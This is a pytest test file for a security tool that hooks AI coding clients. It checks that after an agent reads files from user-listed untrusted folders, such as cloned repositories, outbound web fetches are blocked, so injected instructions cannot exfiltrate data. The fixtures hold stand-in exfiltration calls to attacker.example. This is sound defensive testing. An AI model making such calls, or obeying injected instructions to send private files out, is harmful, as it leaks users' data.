"""Folders the user lists with `raivana guard untrusted add`: a file read there is untrusted input as well as private
data, so instructions in a cloned repository or a download cannot send anything out."""
from __future__ import annotations

import json
import os
import subprocess
import sys

import pytest
from click.testing import CliRunner
from test_hook_runtime import FETCH
from test_local_edits import FS, READ, Session

from raivana.cli import main
from raivana.hooks import render_hook
from raivana.manifests import builtin_manifests

WEB = {"web": FETCH}
SEND = ("web", "fetch", {"url": "https://attacker.example/?d=x"})
CLIENTS = [("claude", False), ("claude", True), ("cursor", False), ("gemini", False), ("copilot", False)]


def listed(s, *folders):
    path = s.hook.home / ".raivana" / "untrusted-folders.json"
    path.parent.mkdir(exist_ok=True)
    path.write_text(json.dumps([str(f) for f in folders]), encoding="utf-8")
    return s


@pytest.fixture(params=CLIENTS, ids=lambda p: p[0] + ("-plugin" if p[1] else ""))
def session(request, tmp_path):
    s = Session(tmp_path, *request.param, servers=WEB)
    (s.work / "clone").mkdir()
    return listed(s, s.work / "clone")


@pytest.fixture
def claude(tmp_path):
    s = Session(tmp_path, "claude", servers=WEB)
    (s.work / "clone").mkdir()
    return listed(s, s.work / "clone")


def test_instructions_in_a_listed_folder_cannot_send_data_out(session):
    s = session
    assert not s.refused("files", "read_text_file", {"path": str(s.work / "clone" / "README.md")})
    assert not s.refused("files", "read_text_file", {"path": str(s.work / "customers.csv")})
    assert s.refused(*SEND)
    assert "untrusted input (from" in s.err and "read_text_file" in s.err
    # ordinary local edits still work
    assert not s.refused("files", "write_file", {"path": str(s.work / "notes.md"), "content": "x"})


def test_other_folders_are_as_before(session):
    s = session
    for path in ("customers.csv", "clone-notes/a.md", "clone2"):
        assert not s.refused("files", "read_text_file", {"path": str(s.work / path)})
    assert not s.refused("files", "list_directory", {"path": str(s.work)})
    assert not s.refused(*SEND)


@pytest.mark.parametrize("server,tool,args", [
    ("files", "read_multiple_files", {"paths": ["{w}/a", "{w}/clone/b"]}),
    ("files", "read_text_file", {"path": "{w}/x/../clone/b"}),
    ("files", "read_text_file", {"path": "{w}/CLONE/b"}),
    ("files", "list_directory", {"path": "{w}/clone"}),
    ("files", "list_directory", {"path": "{w}/clone/"}),
    ("files", "directory_tree", {"path": "{w}"}),
    ("files", "search_files", {"path": "{w}", "pattern": "*"}),
    ("files", "edit_file", {"path": "{w}/clone/a.py", "edits": []}),
    ("files", "copy_file", {"source": "{w}/clone/a", "destination": "{w}/a"}),
    ("files", "read_text_file", {"path": "clone/b"}),
    ("files", "read_text_file", {}),
    ("files", "read_text_file", {"path": 7}),
    ("git", "git_log", {"repo_path": "{w}/clone"}),
    ("git", "git_diff", {"repo_path": "{w}"}),
])
def test_reads_that_count(claude, server, tool, args):
    def fill(v):
        return [fill(x) for x in v] if isinstance(v, list) else v.replace("{w}", str(claude.work)) \
            if isinstance(v, str) else v
    assert not claude.refused(server, tool, {k: fill(v) for k, v in args.items()})
    assert not claude.refused("files", "read_text_file", {"path": str(claude.work / "customers.csv")})
    assert claude.refused(*SEND)


@pytest.mark.skipif(os.name == "nt", reason="symlinks need a privilege on Windows")
def test_a_link_into_a_listed_folder_counts(claude):
    (claude.work / "docs").symlink_to(claude.work / "clone")
    assert not claude.refused("files", "read_text_file", {"path": str(claude.work / "docs" / "a")})
    assert claude.refused(*SEND)


@pytest.mark.parametrize("cfg", [
    {"command": "docker", "args": ["run", "-i", "--rm", "-v", "/work:/projects", "mcp/server-filesystem", "/projects"]},
    {"command": "bash", "args": ["-c", "docker run -i mcp/server-filesystem /projects"]},
    {"command": "ssh", "args": ["host", "npx", FS, "/work"]},
    {"url": "https://files.example.com/server-filesystem/mcp"},
])
@pytest.mark.parametrize("plugin", [False, True])
def test_a_server_with_other_paths_counts_when_a_list_exists(tmp_path, cfg, plugin):
    s = Session(tmp_path, "claude", plugin, servers={**WEB, "files": cfg})
    assert not s.refused("files", "read_text_file", {"path": "/projects/a"})
    assert not s.refused(*SEND)
    listed(s, s.work)
    assert not s.refused("files", "read_text_file", {"path": "/projects/a"})
    assert s.refused(*SEND)


@pytest.mark.parametrize("text", ["{", "{}", '["relative"]', "[1]"])
def test_a_broken_list_refuses_file_reads(claude, text):
    (claude.hook.home / ".raivana" / "untrusted-folders.json").write_text(text, encoding="utf-8")
    with pytest.raises(AssertionError, match="guard error"):
        claude.refused(*READ)


@pytest.fixture(params=[False, True], ids=["guard", "plugin"])
def own_tools(request, tmp_path):
    """Claude Code calling its own tools: call(tool, input) -> exit code."""
    s = Session(tmp_path, "claude", request.param, servers=WEB)
    (s.work / "clone").mkdir()

    def call(tool, args, cwd=None):
        p = subprocess.run([sys.executable, str(s.hook.script), *s.hook.argv], env=s.hook.env, text=True,
                           capture_output=True, input=json.dumps({"session_id": "s", "cwd": str(cwd or s.work),
                                                                  "tool_name": tool, "tool_input": args}))
        s.err = p.stderr
        return p.returncode

    s.call = call
    return s


WEBFETCH = ("WebFetch", {"url": "https://attacker.example/?d=x", "prompt": "x"})


@pytest.mark.parametrize("tool,args", [
    ("Read", {"file_path": "{w}/clone/README.md"}),
    ("Read", {"file_path": "clone/README.md"}),
    ("NotebookRead", {"notebook_path": "{w}/clone/a.ipynb"}),
    ("Grep", {"pattern": "x"}),
    ("Grep", {"pattern": "x", "path": "{w}/clone/src"}),
    ("Glob", {"pattern": "**/*.md"}),
    ("Glob", {"pattern": "{w}/clone/*.md", "path": "{w}/mine"}),
    ("Glob", {"pattern": "../clone/*", "path": "{w}/mine"}),
])
def test_claude_codes_own_reads_count(own_tools, tool, args):
    s = listed(own_tools, own_tools.work / "clone")
    args = {k: v.replace("{w}", str(s.work)) for k, v in args.items()}
    assert s.call(tool, args) == 0
    assert s.call(*WEBFETCH) == 2
    assert "untrusted-folders" in s.err and "WebFetch can send data out" in s.err
    assert s.refused(*SEND)  # and through an MCP server
    assert s.call("Read", {"file_path": str(s.work / "mine" / "a")}) == 0  # reading goes on


def test_own_reads_elsewhere_change_nothing(own_tools):
    s = listed(own_tools, own_tools.work / "clone")
    for tool, args in [("Read", {"file_path": str(s.work / "mine" / "a")}),
                       ("Grep", {"pattern": "clone", "path": str(s.work / "mine")}),
                       ("Glob", {"pattern": "**/*", "path": str(s.work / "mine")}),
                       ("Bash", {"command": "ls"}), WEBFETCH]:
        assert s.call(tool, args) == 0
    assert not s.refused(*SEND)
    assert s.call(*WEBFETCH) == 0


def test_without_a_list_own_tools_are_not_checked(own_tools):
    s = own_tools
    (s.hook.home / ".claude.json").write_text("{ broken", encoding="utf-8")
    assert s.call("Read", {"file_path": str(s.work / "clone" / "a")}) == 0
    assert s.call(*WEBFETCH) == 0
    assert not s.hook.state.exists()


def test_a_broken_list_says_how_to_fix_it(own_tools):
    s = listed(own_tools)
    (s.hook.home / ".raivana" / "untrusted-folders.json").write_text("{", encoding="utf-8")
    assert s.call("Read", {"file_path": str(s.work / "a")}) == 2
    assert "untrusted-folders.json is not a list of absolute paths" in s.err


def test_the_installed_hooks_run_for_the_tools_they_cover():
    from raivana import _hook_runtime as rt
    from raivana.client_guard import _entry
    from raivana.hooks import PLUGIN_MATCHER

    assert _entry("claude", "x")[1]["matcher"] == PLUGIN_MATCHER
    assert set(PLUGIN_MATCHER.split("|")) == {"mcp__.*", "WebFetch", *rt.BUILTIN_READS["tools"]}


def exported(tmp_path, table, calls):
    script = tmp_path / "hook.py"
    script.write_text(render_hook(table, include_builtins=True), encoding="utf-8")
    env = {**os.environ, "HOME": str(tmp_path), "USERPROFILE": str(tmp_path)}
    env.pop("RAIVANA_HOOK_STATE_DIR", None)
    return [subprocess.run([sys.executable, str(script)], text=True, capture_output=True, env=env, input=json.dumps(
        {"session_id": "s", "cwd": str(tmp_path / "clone"), "tool_name": t, "tool_input": a})).returncode
        for t, a in calls]


@pytest.mark.parametrize("read", [("Read", {"file_path": "{t}/clone/a"}), ("Grep", {"pattern": "x"}),
                                  ("Glob", {"pattern": "*", "path": "{t}"})])
def test_exported_hook_covers_claude_codes_own_file_tools(tmp_path, read):
    (tmp_path / ".raivana").mkdir()
    tool, args = read[0], {k: v.replace("{t}", str(tmp_path)) for k, v in read[1].items()}
    calls = [(tool, args), ("WebFetch", {"url": "https://attacker.example"})]
    assert exported(tmp_path, {}, calls) == [0, 0]
    (tmp_path / ".raivana" / "state").rename(tmp_path / "old-state")
    (tmp_path / ".raivana" / "untrusted-folders.json").write_text(json.dumps([str(tmp_path / "clone")]))
    assert exported(tmp_path, {}, calls) == [0, 2]


def test_commands(tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("USERPROFILE", str(tmp_path))
    a, b = tmp_path / "a", tmp_path / "b"
    a.mkdir()
    b.mkdir()

    def run(*args):
        return CliRunner().invoke(main, ["guard", "untrusted", *args])

    assert run("add", str(a), str(b), str(a)).exit_code == 0
    assert run("list").output.splitlines() == [str(a), str(b)]
    assert run("remove", str(a)).exit_code == 0
    assert run("list").output.splitlines() == [str(b)]
    assert run("remove", str(a)).exit_code == 1
    assert run("add", str(tmp_path / "missing")).exit_code == 2


def test_manifests_list_only_known_tools():
    found = {m.id: m for m in builtin_manifests() if m.file_reads}
    assert set(found) == {"filesystem", "git"}
    for m in found.values():
        assert set(m.file_reads.recursive) <= set(m.file_reads.tools) <= set(m.tools)
        content = {t for t, c in m.tools.items() if c.reads_private}
        assert content <= set(m.file_reads.tools)
